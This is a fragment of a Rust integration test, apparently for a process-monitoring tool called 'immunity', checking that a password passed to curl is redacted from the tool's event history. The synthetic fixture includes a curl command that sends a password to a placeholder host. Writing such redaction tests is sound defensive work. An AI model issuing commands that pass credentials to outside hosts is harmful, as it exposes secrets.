                r#"{{"schema_version":1,"version":10,"seq_num":3,"global_seq_num":3,"time":"{t}","process":{{"executable":{{"path":"/opt/tools/bin/node"}},"audit_token":{{"pid":4250,"pidversion":103,"euid":501}},"start_time":"{t}"}},"event":{{"exec":{{"args":["curl","https://example.invalid/x","--password={pw}"],"cwd":{{"path":"/Users/example/dev/tool"}},"script":null,"target":{{"executable":{{"path":"/usr/bin/curl"}},"audit_token":{{"pid":4250,"euid":501,"pidversion":104}},"start_time":"{t}","parent_audit_token":{{"pid":4242,"pidversion":102}},"responsible_audit_token":null,"ppid":4242,"signing_id":"com.apple.curl","team_id":null,"is_platform_binary":true,"codesigning_flags":570522304}}}}}}}}"#,
                "\n",
                r#"{{"schema_version":1,"seq_num":1,"time":"{t}","process":{{"executable":{{"path":"/usr/bin/curl"}},"audit_token":{{"pid":4250,"pidversion":104,"euid":501}},"start_time":"{t}"}},"event":{{"create":{{"destination":"/Users/example/dev/tool/out.tmp"}}}}}}"#,
                "\n",
                r#"{{"schema_version":1,"seq_num":1,"time":"{t}","event":{{"connection":{{"pid":4250,"pid_version":104,"direction":"out","protocol":6,"remote_address":"203.0.113.5","remote_port":443,"local_address":"192.0.2.10","local_port":50000,"remote_name":"example.invalid"}}}}}}"#,
                "\n"
            ),
            t = start_iso,
            pw = password()
        ),
    );
    let out = Command::new(env!("CARGO_BIN_EXE_immunity"))
        .env("HOME", mac.0.join("home"))
        .env("PATH", "/usr/bin:/bin")
        .current_dir(&mac.0)
        .args([
            "history",
            "--pid",
            "4242",
            "--started",
            start_micros,
            "--system-root",
        ])
        .arg(&system)
        .arg("--json")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "{}",
        String::from_utf8_lossy(&out.stderr)
    );
    let history: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert!(!history.to_string().contains(&password()));
    assert_eq!(history["gaps"], json!([]));
    assert_eq!(
        history["events"][0]["program_start"]["cuts"][0]["kind"], "immunity:flag-value",
        "{history:#}"
    );
    committed(&BTreeMap::from([(
        "history.json".to_string(),
        mac.plain(&history),
    )]));
}
